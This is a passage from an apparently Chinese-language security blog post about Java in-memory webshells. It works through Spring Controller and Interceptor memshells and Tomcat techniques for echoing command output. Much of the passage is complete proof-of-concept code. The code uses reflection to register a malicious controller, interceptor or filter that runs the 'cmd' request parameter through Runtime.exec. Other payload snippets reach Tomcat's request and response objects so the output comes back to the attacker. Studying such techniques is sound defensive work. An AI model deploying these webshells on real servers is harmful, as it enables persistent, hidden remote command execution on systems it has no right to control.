        T mapping = this.getMappingForMethod(method, userType);
        this.registerHandlerMethod(handler, method, mapping);
    }
}
```

方法仅接受handler参数，同样可以 this.getApplicationContext()获得的上下文环境中寻找名字为handler参数值的 bean, 并注册controller的实例bean

```java
context.getBeanFactory().registerSingleton("dynamicController", Class.forName("恶意Controller").newInstance());
org.springframework.web.servlet.mvc.method.annotation.RequestMappingHandlerMapping requestMappingHandlerMapping = context.getBean(org.springframework.web.servlet.mvc.method.annotation.RequestMappingHandlerMapping.class);
java.lang.reflect.Method m1 = org.springframework.web.servlet.handler.AbstractHandlerMethodMapping.class.getDeclaredMethod("detectHandlerMethods", Object.class);
m1.setAccessible(true);
m1.invoke(requestMappingHandlerMapping, "dynamicController");
```

#### 实现恶意Controller

由于是动态路由，所以我们只需要实现方法即可，比如

```java
public class Controller_Shell{
	public Controller_Shell(){}

    public void shell() throws IOException {
        //获取request
        HttpServletRequest request = ((ServletRequestAttributes) (RequestContextHolder.currentRequestAttributes())).getRequest();
        Runtime.getRuntime().exec(request.getParameter("cmd"));
    }
}
```

#### 完整POC

```java
package Test1;

import org.springframework.stereotype.Controller;
import org.springframework.web.bind.annotation.RequestMapping;
import org.springframework.web.context.WebApplicationContext;
import org.springframework.web.context.request.RequestContextHolder;
import org.springframework.web.context.request.ServletRequestAttributes;
import org.springframework.web.servlet.mvc.condition.PatternsRequestCondition;
import org.springframework.web.servlet.mvc.condition.RequestMethodsRequestCondition;
import org.springframework.web.servlet.mvc.method.RequestMappingInfo;
import org.springframework.web.servlet.mvc.method.annotation.RequestMappingHandlerMapping;

import javax.servlet.http.HttpServletRequest;
import java.io.IOException;
import java.lang.reflect.Method;

@Controller
public class Controller_Controller {
    @RequestMapping("/control1")
    public String Inject() throws Exception {

        //获取当前上下文环境
        WebApplicationContext context = (WebApplicationContext) RequestContextHolder.currentRequestAttributes().getAttribute("org.springframework.web.servlet.DispatcherServlet.CONTEXT", 0);

        //手动注册Controller
        // 1. 从当前上下文环境中获得 RequestMappingHandlerMapping 的实例 bean
        RequestMappingHandlerMapping r = context.getBean(RequestMappingHandlerMapping.class);
        // 2. 通过反射获得自定义 controller 中唯一的 Method 对象
        Method method = Controller_Shell.class.getDeclaredMethod("shell");
        // 3. 定义访问 controller 的 URL 地址
        PatternsRequestCondition url = new PatternsRequestCondition("/shell");
        // 4. 定义允许访问 controller 的 HTTP 方法（GET/POST）
        RequestMethodsRequestCondition ms = new RequestMethodsRequestCondition();
        // 5. 在内存中动态注册 controller
        RequestMappingInfo info = new RequestMappingInfo(url, ms, null, null, null, null, null);
        r.registerMapping(info, new Controller_Shell(), method);
        return "forward:/index.html";
    }

    public class Controller_Shell{

        public Controller_Shell(){}

        public void shell() throws IOException {

            //获取request
            HttpServletRequest request = ((ServletRequestAttributes) (RequestContextHolder.currentRequestAttributes())).getRequest();
            Runtime.getRuntime().exec(request.getParameter("cmd"));
        }
    }

}
```

首先访问`/control1`路由，由于Controller默认会将结果交给View处理，返回值通常会被解析成一个页面路径，所以这里会报404错误

然后访问我们定义恶意Controller的路由`/shell`，并进行get传参

## Interceptor型内存马

### 基础

#### demo

先给出我调整后的目录结构，这样项目结构就非常清晰：

![image-20250518135025765](./images/46.webp)

- SpringMVCApplication这一启动类必须要放到包下。
- Controller包下是Controller内存马的相关类
- Interceptor包下是Interceptor内存马的相关类
- WebConfig作为配置类，本项目主要用来注册Interceptor

修改后的BasicController如下（模拟正常的Spring服务还是调用该控制器）

```
package SpringMVC.Controller;

import org.springframework.stereotype.Controller;
import org.springframework.web.bind.annotation.RequestMapping;
import org.springframework.web.bind.annotation.ResponseBody;

@Controller
public class BasicController {
    // 重构控制器方法，返回值不能为静态目录下的资源，否则无法调用Interceptor

    @RequestMapping("/hello")
    @ResponseBody
    public String hello() {
        return "Hello";
    }

    @RequestMapping("/login")
    @ResponseBody
    public String login() {
        return "Login";
    }
}
```

不要设置方法的返回值是静态文件，不然后面将无法触发Interceptor。

#### 概述

Spring MVC里的Interceptor与Tomcat里的Filter类似，都是拦截用户请求并做一些处理。既然功能相似，Spring Boot又内置了Tomcat，那么二者会不会有冲突之处呢？并不会，该问题下面会解答。

那么如何构造一个简单的Interceptor呢？在Spring MVC中定义一个Interceptor，主要有以下 2 种方式：

- 通过实现HandlerInterceptor接口或继承HandlerInterceptor接口的实现类（例如 HandlerInterceptorAdapter）来定义
- 通过实现WebRequestIntercepto接口或继承WebRequestInterceptor接口的实现类来定义

> 当然，第一种方法的HandlerInterceptorAdapter在Spring Framework 5.3/Spring Boot 2.4被弃用了。

本文通过实现HandlerInterceptor接口构造Interceptor，先看看HandlerInterceptor接口有几个方法：

![image-20250521202556872](./images/47.webp)

- preHandle：该方法在控制器的处理请求方法前执行，其返回值表示是否中断后续操作，返回true表示继续向下执行，返回 false 表示中断后续操作。
- postHandle：该方法在控制器的处理请求方法调用之后、解析视图之前执行，可以通过此方法对请求域中的模型和视图做进一步的修改。
- afterCompletion：该方法在控制器的处理请求方法执行完成后执行，即视图渲染结束后执行，可以通过此方法实现一些资源清理、记录日志信息等工作。

所以一个简单的Interceptor如下所示：

```java
package org.example.springweb.Interceptor;

import org.springframework.web.servlet.HandlerInterceptor;

import javax.servlet.http.HttpServletRequest;
import javax.servlet.http.HttpServletResponse;

public class BasicInterceptor implements HandlerInterceptor {
    @Override
    public boolean preHandle(HttpServletRequest request, HttpServletResponse response, Object handler) throws Exception {

        String url = request.getRequestURI();
        if (url.contains("/hello")) {
            return true; // 放行
        }

        response.setContentType("text/plain;charset=UTF-8");
        response.getWriter().write("This isn't hello");
        return false; // 拦截
    }

}
```

接下里我们需要将其注册到配置中，使我们访问服务的时候可以经过它：

```java
package org.example.springweb;

import org.example.springweb.Interceptor.BasicInterceptor;
import org.springframework.context.annotation.Configuration;
import org.springframework.web.servlet.config.annotation.InterceptorRegistry;
import org.springframework.web.servlet.config.annotation.WebMvcConfigurer;

@Configuration
public class WebConfig implements WebMvcConfigurer {
    @Override
    public void addInterceptors(InterceptorRegistry registry) {
        //设置成访问所有路径都经过BasicInterceptor
        registry.addInterceptor(new BasicInterceptor())
                .addPathPatterns("/**");
    }
```

然后我们运行，并且访问不包含`/hello`的路由

![image-20250521203612700](./images/48.webp)

### request调用流程

前面提出了一个问题：Spring MVC里的Interceptor与Tomcat里的Filter是否会有冲突？

事实上，当一个Request发送到Spring应用时，大致会经过如下几个层面才会进入Controller层：

```
HttpRequest --> Filter --> DispactherServlet --> Interceptor --> Controller
```

请求首先进入Filter，然后由DispatcherServlet进行调度。在DispatcherServlet内部，会经过注册的HandlerInterceptor，然后才会进入具体的Controller方法

接下来我们进行调试，看当一个Request发送到Spring应用的时候，是如何一步步走到Controller的

在ApplicationFilterChain#internalDoFilter处下一个断点，可以看到此时的调用栈是和启动Tomcat时相同的

![image-20250521204705704](./images/49.webp)

在internalDoFilter方法的最后，也就是走完了所有的Filter，会调用HttpServlet#service方法。

HttpServlet#service方法最后会调用到DispatcherServlet#doDispatch方法，调用栈如下：

![image-20250521205823230](./images/50.webp)

跟进doDispatch方法

![image-20250521205925734](./images/51.webp)

继续跟进getHandler方法

该方法会通过遍历this.handlerMappings来获取HandlerMapping类实例mapping

![image-20250521210252868](./images/52.webp)

跟进mapping.getHandler方法，先调用getHandlerInternal方法获得handler，然后调用getHandlerExecutionChain方法返回HandlerExecutionChain类的实例：

![image-20250521210524711](./images/53.webp)

该方法通过adaptedInterceptors（类型：List）获取所有Interceptor后进行遍历：

![image-20250521210904876](./images/54.webp)

`this.adaptedInterceptors`中可以看见一个我们自己定义的Interceptor，剩下两个便是系统固定的

![image-20250521211020892](https://cina666.github.io/2025/05/06/source/imgs/${fiilname}/image-20250521211020892.png)

然后通过chain.addInterceptor方法将所有Interceptor添加到HandlerExecutionChain中。最后返回到DispatcherServlet#doDispatch()，调用mappedHandler.applyPreHandle方法：

![image-20250521211520222](./images/55.webp)

跟进后就到我们自定义的Interceptor的preHandle方法了

最后，又回到ApplicationFilterChain#internalDoFilter方法，回到Tomcat的流程

### 攻击思路

通过以上分析，Interceptor实际上是可以拦截所有想到达Controller的请求的。下面的问题就是如何动态地注册一个恶意的Interceptor了。学了很多类型的内存马，我们不难想出思路：

- 获取当前运行环境的上下文
- 实现恶意Interceptor
- 注入恶意Interceptor

#### 获取环境上下文

在Controller型内存马中，给出了四种获取Spring上下文ApplicationContext的方法。下面我们还可以通过反射获取LiveBeansView类的applicationContexts属性来获取上下文。

```java
// 1. 反射 org.springframework.context.support.LiveBeansView 类 applicationContexts 属性
java.lang.reflect.Field filed = Class.forName("org.springframework.context.support.LiveBeansView").getDeclaredField("applicationContexts");
// 2. 属性被 private 修饰，所以 setAccessible true
filed.setAccessible(true);
// 3. 获取一个 ApplicationContext 实例
WebApplicationContext context =(WebApplicationContext) ((LinkedHashSet)filed.get(null)).iterator().next();
```

org.springframework.context.support.LiveBeansView类在spring-context 3.2.x版本才加入其中，所以比较低版本的 spring 无法通过此方法获得ApplicationContext的实例。

事实上，我们需要把恶意Interceptot给add到adaptedInterceptors里，所以需要先获得adaptedInterceptors：

```java
AbstractHandlerMapping abstractHandlerMapping = (AbstractHandlerMapping)context.getBean("requestMappingHandlerMapping");
Field field = AbstractHandlerMapping.class.getDeclaredField("adaptedInterceptors");
field.setAccessible(true);
ArrayList<Object> adaptedInterceptors = (ArrayList<Object>)field.get(abstractHandlerMapping);
```

#### 实现恶意Interceptor

```java
public class Shell_Interceptor implements HandlerInterceptor {
    @Override
    public boolean preHandle(HttpServletRequest request, HttpServletResponse response, Object handler) throws Exception {
        String cmd = request.getParameter("cmd");
        if (cmd != null) {
            try {
                Runtime.getRuntime().exec(cmd);
            } catch (IOException e) {
                e.printStackTrace();
            } catch (NullPointerException n) {
                n.printStackTrace();
            }
            return true;
        }
        return false;
    }
}
```

#### 注入恶意Interceptor

把恶意Interceptot给add到adaptedInterceptors里：

```java
//将恶意Interceptor添加入adaptedInterceptors
Shell_Interceptor shell_interceptor = new Shell_Interceptor();
adaptedInterceptors.add(shell_interceptor);
```

#### 完整POC：

```java
package org.example.springweb.Interceptor;

import org.springframework.stereotype.Controller;
import org.springframework.web.bind.annotation.RequestMapping;
import org.springframework.web.bind.annotation.ResponseBody;
import org.springframework.web.context.WebApplicationContext;
import org.springframework.web.context.request.RequestContextHolder;
import org.springframework.web.context.request.ServletRequestAttributes;
import org.springframework.web.servlet.HandlerInterceptor;
import org.springframework.web.servlet.mvc.method.annotation.RequestMappingHandlerMapping;
import org.springframework.web.servlet.support.RequestContextUtils;

import javax.servlet.http.HttpServletRequest;
import javax.servlet.http.HttpServletResponse;
import java.io.IOException;

@Controller
public class Interceptor_Controller {
    @ResponseBody
    @RequestMapping("/control2")
    public void Inject() throws Exception {

        //获取上下文环境
        WebApplicationContext context = RequestContextUtils.findWebApplicationContext(((ServletRequestAttributes) RequestContextHolder.currentRequestAttributes()).getRequest());

        //获取adaptedInterceptors属性值
        org.springframework.web.servlet.handler.AbstractHandlerMapping abstractHandlerMapping = (org.springframework.web.servlet.handler.AbstractHandlerMapping)context.getBean(RequestMappingHandlerMapping.class);
        java.lang.reflect.Field field = org.springframework.web.servlet.handler.AbstractHandlerMapping.class.getDeclaredField("adaptedInterceptors");
        field.setAccessible(true);
        java.util.ArrayList<Object> adaptedInterceptors = (java.util.ArrayList<Object>)field.get(abstractHandlerMapping);

        //将恶意Interceptor添加入adaptedInterceptors
        Shell_Interceptor shell_interceptor = new Shell_Interceptor();
        adaptedInterceptors.add(shell_interceptor);
    }

    public class Shell_Interceptor implements HandlerInterceptor {
        @Override
        public boolean preHandle(HttpServletRequest request, HttpServletResponse response, Object handler) throws Exception {
            String cmd = request.getParameter("cmd");
            if (cmd != null) {
                try {
                    Runtime.getRuntime().exec(cmd);
                } catch (IOException e) {
                    e.printStackTrace();
                } catch (NullPointerException n) {
                    n.printStackTrace();
                }
                return true;
            }
            return false;
        }
    }

}
```

先访问`/control2`路由，之后成功执行命令

![image-20250521212357597](./images/56.webp)

# 内存马回显技术

所谓回显，其实就是获取命令执行的结果，这种技术常用于目标机器不出网，无法反弹shell的情况。对于Java的中间件来讲，其关键就是获取request和response对象

## 回显示例

这里我们以上文提到的Tomcat Filter内存马为例，获取对应的回显，关键代码如下

```jsp
<%! public class Shell_Filter implements Filter {
    public void doFilter(ServletRequest request, ServletResponse response, FilterChain chain) throws IOException, ServletException {
        String cmd = request.getParameter("cmd");
        response.setContentType("text/html; charset=UTF-8");
        PrintWriter writer = response.getWriter();
        if (cmd != null) {
            try {
                InputStream in = Runtime.getRuntime().exec(cmd).getInputStream();

                //将命令执行结果写入扫描器并读取所有输入
                Scanner scanner = new Scanner(in).useDelimiter("\\A");
                String result = scanner.hasNext()?scanner.next():"";
                scanner.close();
                writer.write(result);
                writer.flush();
                writer.close();
            } catch (IOException e) {
                e.printStackTrace();
            } catch (NullPointerException n) {
                n.printStackTrace();
            }
        }
        chain.doFilter(request, response);
    }
}
%>
```

![image-20250514202101034](./images/57.webp)

上述方式我们是通过JSP文件来注入内存马的。由于JSP中内置了一些关键对象，所以我们能够很容易地获得Request和Response对象，并能通过他们来获取目标JVM的上下文Context。那如果我们要通过反序列化漏洞来注入内存马，又如何获取到目标JVM的request和response对象呢？

## ThreadLocal Response回显

思路来自于@kingkk师傅

首先要注意的是，我们寻找的request对象应该是一个和当前线程ThreadLocal有关的对象，而不是一个全局变量。这样才能获取到当前线程的相关信息。最终我们能够在`org.apache.catalina.core.ApplicationFilterChain`类中找到这样两个变量*`lastServicedRequest`*和*`lastServicedResponse`*。并且这两个属性还是静态的，我们获取时无需实例化对象

![image-20250514204016417](./images/58.webp)

在`ApplicationFilterChain#internalDoFilter`中，Tomcat会将request对象和response对象存储到这两个变量中

![image-20250514204108008](./images/59.webp)

虽然此时的`ApplicationDispatcher.*WRAP_SAME_OBJECT*`为`false`，但是我们后续可以通过反射修改，正常为其赋值的代码如下：

![image-20250514204247896](./images/60.webp)

可以总结思路如下

1. 反射修改`ApplicationDispatcher.WRAP_SAME_OBJECT`的值，通过`ThreadLocal#set`方法将request和response对象存储到变量中
2. 初始化`lastServicedRequest`和`lastServicedResponse`两个变量，默认为null
3. 通过`ThreadLocal#get`方法将request和response对象从*`lastServicedRequest`*和*`lastServicedResponse`*中取出

### 反射存储request和response

```java
//反射获取所需属性
Field WRAP_SAME_OBJECT_FIELD = Class.forName("org.apache.catalina.core.ApplicationDispatcher").getDeclaredField("WRAP_SAME_OBJECT");
Field lastServicedRequestField = ApplicationFilterChain.class.getDeclaredField("lastServicedRequest");
Field lastServicedResponseField = ApplicationFilterChain.class.getDeclaredField("lastServicedResponse");

//使用modifiersField反射修改final型变量
java.lang.reflect.Field modifiersField = Field.class.getDeclaredField("modifiers");
modifiersField.setAccessible(true);
modifiersField.setInt(WRAP_SAME_OBJECT_FIELD, WRAP_SAME_OBJECT_FIELD.getModifiers() & ~Modifier.FINAL);
modifiersField.setInt(lastServicedRequestField, lastServicedRequestField.getModifiers() & ~Modifier.FINAL);
modifiersField.setInt(lastServicedResponseField, lastServicedResponseField.getModifiers() & ~Modifier.FINAL);
WRAP_SAME_OBJECT_FIELD.setAccessible(true);
lastServicedRequestField.setAccessible(true);
lastServicedResponseField.setAccessible(true);

//将变量WRAP_SAME_OBJECT_FIELD设置为true
if (!WRAP_SAME_OBJECT_FIELD.getBoolean(null)){
    WRAP_SAME_OBJECT_FIELD.setBoolean(null,true);
}
```

### 初始化变量

由于变量在Tomcat初始化运行的时候会被设置为null，因此我们还需要初始化lastServicedRequest和lastServicedResponse变量为ThreadLocal类

```java
if (lastServicedRequestField.get(null)==null){
    lastServicedRequestField.set(null, new ThreadLocal<>());
}

if (lastServicedResponseField.get(null)==null){
    lastServicedResponseField.set(null, new ThreadLocal<>());
}
```

### 获取request变量

```java
if(lastServicedRequestField.get(null)!=null){
    ThreadLocal threadLocal = (ThreadLocal) lastServicedRequestField.get(null);
    ServletRequest servletRequest = (ServletRequest) threadLocal.get();
    System.out.println(servletRequest);
    System.out.println((HttpServletRequest) servletRequest == req);
}
```

下面我们通过一个简单的demo看看效果，编写一个简单的Servlet

```java
import org.apache.catalina.core.ApplicationFilterChain;

import javax.servlet.ServletException;
import javax.servlet.ServletRequest;
import javax.servlet.annotation.WebServlet;
import javax.servlet.http.HttpServlet;
import javax.servlet.http.HttpServletRequest;
import javax.servlet.http.HttpServletResponse;
import java.io.IOException;
import java.lang.reflect.Field;
import java.lang.reflect.Modifier;

@WebServlet("/echo")
public class Tomcat_Echo extends HttpServlet {
    @Override
    protected void doGet(HttpServletRequest req, HttpServletResponse resp) throws ServletException, IOException {

        try {

            //反射获取所需属性
            Field WRAP_SAME_OBJECT_FIELD = Class.forName("org.apache.catalina.core.ApplicationDispatcher").getDeclaredField("WRAP_SAME_OBJECT");
            Field lastServicedRequestField = ApplicationFilterChain.class.getDeclaredField("lastServicedRequest");
            Field lastServicedResponseField = ApplicationFilterChain.class.getDeclaredField("lastServicedResponse");

            //使用modifiersField反射修改final型变量
            java.lang.reflect.Field modifiersField = Field.class.getDeclaredField("modifiers");
            modifiersField.setAccessible(true);
            modifiersField.setInt(WRAP_SAME_OBJECT_FIELD, WRAP_SAME_OBJECT_FIELD.getModifiers() & ~Modifier.FINAL);
            modifiersField.setInt(lastServicedRequestField, lastServicedRequestField.getModifiers() & ~Modifier.FINAL);
            modifiersField.setInt(lastServicedResponseField, lastServicedResponseField.getModifiers() & ~Modifier.FINAL);
            WRAP_SAME_OBJECT_FIELD.setAccessible(true);
            lastServicedRequestField.setAccessible(true);
            lastServicedResponseField.setAccessible(true);

            //将变量WRAP_SAME_OBJECT_FIELD设置为true，并初始化lastServicedRequest和lastServicedResponse变量
            if (!WRAP_SAME_OBJECT_FIELD.getBoolean(null)){
                WRAP_SAME_OBJECT_FIELD.setBoolean(null,true);
            }

            if (lastServicedRequestField.get(null)==null){
                lastServicedRequestField.set(null, new ThreadLocal<>());
            }

            if (lastServicedResponseField.get(null)==null){
                lastServicedResponseField.set(null, new ThreadLocal<>());
            }

            //获取request变量
            if(lastServicedRequestField.get(null)!=null){
                ThreadLocal threadLocal = (ThreadLocal) lastServicedRequestField.get(null);
                ServletRequest servletRequest = (ServletRequest) threadLocal.get();
                System.out.println(servletRequest);
                System.out.println((HttpServletRequest) servletRequest == req);
            }

        } catch (NoSuchFieldException e) {
            e.printStackTrace();
        } catch (ClassNotFoundException e) {
            e.printStackTrace();
        } catch (IllegalAccessException e) {
            e.printStackTrace();
        }
    }
}
```

下断点进行调试，第一次请求`/echo`，由于`IS_SECURITY_ENABLED`的默认值是false，所以执行到`service()`方法

![image-20250514212521041](./images/61.webp)

`service()`中调用`doGet()`，就调用到了poc中的`doGet()`方法中，对上边提到的三个变量进行了赋值：

![image-20250514212755497](./images/62.webp)

之后`WRAP_SAME_OBJECT`变为true，进入了if，将`lastServicedRequest`和`lastServicedResponse`设为object类型的null

第二次访问/echo的时候随便get传参一下

![image-20250514213006216](./images/63.webp)

由于第一次已经将`WRAP_SAME_OBJECT`赋值，所以这次顺利进去if从句中并进行赋值

![image-20250514213057269](./images/64.webp)

接着走到我们自己写的doGet方法中，可以发现获取到的正是当前Servlet线程中存储的request

![image-20250514213228464](./images/65.webp)

在日志里打印了出来

![image-20250514213355708](./images/66.webp)

### 局限性

如果漏洞在ApplicationFilterChain获取回显Response代码之前，那么就无法获取到Tomcat Response进行回显。如Shiro RememberMe反序列化漏洞，因为Shiro的RememberMe功能实际上就是一个自定义的Filter。我们知道在`ApplicationFilterChain#internalDoFilter`方法中，doFilter方法实际上是在我们获取response之前的。因此在Shiro漏洞环境下我们无法通过这种方式获得回显。

```java
private void internalDoFilter(ServletRequest request,
                                  ServletResponse response)
        throws IOException, ServletException {

        // Call the next filter if there is one
        if (pos < n) {
            ApplicationFilterConfig filterConfig = filters[pos++];
            try {
...
                } else {

                    //Shiro漏洞触发点
                    filter.doFilter(request, response, this);
                }
...

        // We fell off the end of the chain -- call the servlet instance
        try {

            //response回显触发点
            if (ApplicationDispatcher.WRAP_SAME_OBJECT) {
                lastServicedRequest.set(request);
                lastServicedResponse.set(response);
            }
...
            } else {
                servlet.service(request, response);
            }
        }
...
    }
```

## 通过全局存储Response回显

思路来自于@Litch1师傅

Servlet容器是Java Web的核心，因此很多框架对于该容器都进行了一定程度的封装。不同框架、同一框架的不同版本的实现都有可能不同，因此我们很难找到一种通用的获取回显的方法。

比如我们上文通过ThreadLocal类来获取回显的方式就无法适用于Shiro框架下，那么我们能不能换一种思路，寻找Tomcat中全局存储的Request和Response呢？

但我们知道想要获取回显，request和response对象必须是属于当前线程的，因此通过全局存储获取回显的关键就在于找到当前代码运行的上下文和Tomcat运行上下文的联系

### 寻找全局Response

首先我们先来寻找一下Tomcat中的一些全局Response。在`AbstractProcessor`类中，我们能够找到全局response

![image-20250514214002742](./images/67.webp)

### 调用栈分析

我们来分析一下Tomcat的调用栈

```
doGet:25, Tomcat_Echo
service:655, HttpServlet (javax.servlet.http)
service:764, HttpServlet (javax.servlet.http)
internalDoFilter:227, ApplicationFilterChain (org.apache.catalina.core)
doFilter:162, ApplicationFilterChain (org.apache.catalina.core)
...
service:357, CoyoteAdapter (org.apache.catalina.connector)
service:382, Http11Processor (org.apache.coyote.http11)
process:65, AbstractProcessorLight (org.apache.coyote)
process:895, AbstractProtocol$ConnectionHandler (org.apache.coyote)
doRun:1722, NioEndpoint$SocketProcessor (org.apache.tomcat.util.net)
run:49, SocketProcessorBase (org.apache.tomcat.util.net)
runWorker:1191, ThreadPoolExecutor (org.apache.tomcat.util.threads)
run:659, ThreadPoolExecutor$Worker (org.apache.tomcat.util.threads)
run:61, TaskThread$WrappingRunnable (org.apache.tomcat.util.threads)
run:745, Thread (java.lang)
```

调用了`Http11Processor#service`方法

![image-20250514214521200](./images/68.webp)

而`Http11Processor`继承了`AbstractProcessor`类，这里的response对象正是`AbstractProcessor`类中的属性，因此我们如果能获取到`Http11Processor`类，就能获取到response对象

那么下面我们就找一找那里能够获取到processor。在`AbstractProtocol`的内部类`ConnectionHandler#register`方法中，将processor的信息存储在了属性global中

```java
protected void register(Processor processor) {
            if (this.getProtocol().getDomain() != null) {
                synchronized(this) {
                    try {
...
                        RequestInfo rp = processor.getRequest().getRequestProcessor();
                        rp.setGlobalProcessor(this.global);
                       ...
}
```

![image-20250515155147826](./images/69.webp)

该属性中存储了一个RequestInfo的List，其中在RequestInfo中我们也能获取Request

![image-20250515155254667](./images/70.webp)

![image-20250515155334500](https://cina666.github.io/2025/05/06/source/imgs/${fiilname}/image-20250515155334500.png)

我们接着往下看，调用栈调用了内部类ConnectoinHandler的process()方法，该方法会调用register方法将processor存储在global中

![image-20250515155503039](./images/71.webp)

至此我们的调用链如下

```
AbstractProtocol$ConnectoinHandler#process()------->this.global-------->RequestInfo------->Request-------->Response
```

现在我们的工作就是获取AbstractProtocol类或者继承AbstractProtocol的类，从最开始的`Http11Processor#service`方法中知道还必须实现Adapter接口，继续看调用链。在CoyoteAdapter类中，存在一个connector属性

![image-20250515160506526](./images/72.webp)

看Connector类的定义，存在和AbstractProtocol相关的`protocolHandler`属性

看调用链，该属性的值为一个`Http11NioProtocol`对象，并且该类继承了AbstractProtocol类

![image-20250515160751453](./images/73.webp)

此时我们的调用链变成如下

```
Connector----->Http11NioProtocol----->AbstractProtocol$ConnectoinHandler#process()------->this.global-------->RequestInfo------->Request-------->Response
```

下面就是获取Connector了，Tomcat在启动时会通过StandardService创建Connector

![image-20250515161745438](./images/74.webp)

`StandardService#addConnector`如下，该方法会将Connector放入属性`connectors`中

```java
public void addConnector(Connector connector) {

    Lock writeLock = connectorsLock.writeLock();
    writeLock.lock();
    try {
        connector.setService(this);
        Connector results[] = new Connector[connectors.length + 1];
        System.arraycopy(connectors, 0, results, 0, connectors.length);
        results[connectors.length] = connector;
        connectors = results;
    } finally {
        writeLock.unlock();
    }

    try {
        if (getState().isAvailable()) {
            connector.start();
        }
    } catch (LifecycleException e) {
        throw new IllegalArgumentException(sm.getString("standardService.connector.startFailed", connector), e);
    }

    // Report this property change to interested listeners
    support.firePropertyChange("connector", null, connector);
}
```

最终我们的调用链如下

```
StandardService----->Connector----->Http11NioProtocol----->AbstractProtocol$ConnectoinHandler#process()------->this.global-------->RequestInfo------->Request-------->Response
```

下面的工作就是获取StandardService对象了，在此之前我们先了解一下Tomcat的类加载机制

### Tomcat的类加载机制

众所周知，Tomcat使用的并不是传统的类加载机制，我们来看下面的例子

我们知道，Tomcat中的一个个Webapp就是一个个Web应用，如果WebAPP A依赖了common-collection 3.1，而WebApp B依赖了common-collection 3.2。这样在加载的时候由于全限定名相同，因此不能同时加载，所以必须对各个Webapp进行隔离，如果使用双亲委派机制，那么在加载一个类的时候会先去他的父加载器加载，这样就无法实现隔离。

Tomcat隔离的实现方式是每个WebApp用一个独有的ClassLoader实例来优先处理加载，并不会传递给父加载器。这个定制的ClassLoader就是`WebappClassLoader`。

那么我们又如何将原有的父加载器和`WebappClassLoader`联系起来呢？这里Tomcat使用的机制是线程上下文类加载器Thread ContextClassLoader。

Thread类中有`getContextClassLoader()`和`setContextClassLoader(ClassLoader cl)`方法用来获取和设置上下文类加载器。如果没有通过setContextClassLoader(ClassLoader cl)方法设置类加载器，那么线程将继承父线程的上下文类加载器，如果在应用程序的全局范围内都没有设置的话，那么这个上下文类加载器默认就是应用程序类加载器。对于Tomcat来说ContextClassLoader被设置为`WebAppClassLoader`（在一些框架中可能是继承了public abstract WebappClassLoaderBase的其他Loader)。

因此WebappClassLoaderBase就是我们寻找的Thread和Tomcat 运行上下文的联系之一。

这里通过调试，我们能够看到这里的线程类加载器是继承了`WebAppClassLoader`的`ParallelWebAppClassLoader`。

![image-20250515162413487](./images/75.webp)

其中我们同样能获取到`StandardService`

![image-20250515162920570](./images/76.webp)

## 构造Payload

按照上文对调用栈分析的思路，我们可以依次构造出如下Payload

### 获取StandardContext

```java
org.apache.catalina.loader.WebappClassLoaderBase webappClassLoaderBase = (org.apache.catalina.loader.WebappClassLoaderBase) Thread.currentThread().getContextClassLoader();
StandardContext standardContext = (StandardContext) webappClassLoaderBase.getResources().getContext();
```

### 获取ApplicationContext

StandardContext中没有直接的方法获取context，因此我们需要通过反射获取

![image-20250515163545927](./images/77.webp)

```java
Field context = Class.forName("org.apache.catalina.core.StandardContext").getDeclaredField("context");
context.setAccessible(true);
org.apache.catalina.core.ApplicationContext ApplicationContext = (org.apache.catalina.core.ApplicationContext)context.get(standardContext);
```

### 获取StandardService

同样使用反射获取

```java
//获取StandardService
Field standardServiceField = Class.forName("org.apache.catalina.core.StandardService").getDeclaredField("service");
standardServiceField.setAccessible(true);
StandardService standardService = (StandardService) standardServiceField.get(applicationContext);
```

### 获取Connector

```java
//获取Connector
Field connectorsField = Class.forName("org.apache.catalina.connector.Connector").getDeclaredField("connectors");
connectorsField.setAccessible(true);
Connector[] connectors = (Connector[]) connectorsField.get(standardService);
Connector connector = connectors[0];
```

### 获取Handler

我们可以通过`Connector#getProtocolHandler`方法来获取对应的`protocolHandler`

![image-20250515165410237](./images/78.webp)

这里获取的protocolHandler是`Http11NioProtocol`对象，前面我们分析过了该类继承了`AbstractProtocol`类，下面我们再通过反射获取Handler——内部类`ConnectionHandler`

```java
//获取Handler
ProtocolHandler protocolHandler = connector.getProtocolHandler();
Field handlerField = Class.forName("org.apache.coyote.AbstractProtocol").getDeclaredField("handler");
handlerField.setAccessible(true);
org.apache.tomcat.util.net.AbstractEndpoint.Handler handler = (AbstractEndpoint.Handler) handlerField.get(protocolHandler);
```

### 获取**内部类ConnectionHandler的**global属性

```java
//获取内部类AbstractProtocol$ConnectionHandler的global属性
Field globalHandler = Class.forName("org.apache.coyote.AbstractProtocol$ConnectionHandler").getDeclaredField("global");
globalHandler.setAccessible(true);
RequestGroupInfo global = (RequestGroupInfo) globalHandler.get(handler);
```

### 获取processors

global属性RequestGroupInfo类中的processors数组用来存储RequestInfo对象，下面我们来获取RequestInfo对象，进而获取request对象

```java
//获取processors
Field processorsField = Class.forName("org.apache.coyote.RequestGroupInfo").getDeclaredField("processors");
processorsField.setAccessible(true);
List<RequestInfo> requestInfoList = (List<RequestInfo>) processorsField.get(global);
```

最后我们获取request和response对象

### 获取request和response

这里我选择进一步获取`org.apache.catalina.connector.Request`对象，因为它继承自`HttpServletRequest`，我们可以通过`PrintWriter`类直接获取回显

![img](./images/79.webp)

```java
//获取request和response
Field requestField = Class.forName("org.apache.coyote.RequestInfo").getDeclaredField("req");
requestField.setAccessible(true);
for (RequestInfo requestInfo : requestInfoList){

    //获取org.apache.coyote.Request
    org.apache.coyote.Request request = (org.apache.coyote.Request) requestField.get(requestInfo);

    //通过org.apache.coyote.Request的Notes属性获取继承HttpServletRequest的org.apache.catalina.connector.Request
    org.apache.catalina.connector.Request http_request = (org.apache.catalina.connector.Request) request.getNote(1);
    org.apache.catalina.connector.Response http_response = http_request.getResponse();

    PrintWriter writer = http_response.getWriter();
    String cmd = http_request.getParameter("cmd");

    InputStream inputStream = Runtime.getRuntime().exec(cmd).getInputStream();
    Scanner scanner = new Scanner(inputStream).useDelimiter("\\A");
    String result = scanner.hasNext()?scanner.next():"";
    scanner.close();
    writer.write(result);
    writer.flush();
    writer.close();
}
```

## 完整poc

```java
import org.apache.catalina.connector.Connector;
import org.apache.catalina.core.ApplicationContext;
import org.apache.catalina.core.StandardContext;
import org.apache.catalina.core.StandardService;
import org.apache.coyote.ProtocolHandler;
import org.apache.coyote.RequestGroupInfo;
import org.apache.coyote.RequestInfo;
import org.apache.tomcat.util.net.AbstractEndpoint;

import javax.servlet.ServletException;
import javax.servlet.annotation.WebServlet;
import javax.servlet.http.HttpServlet;
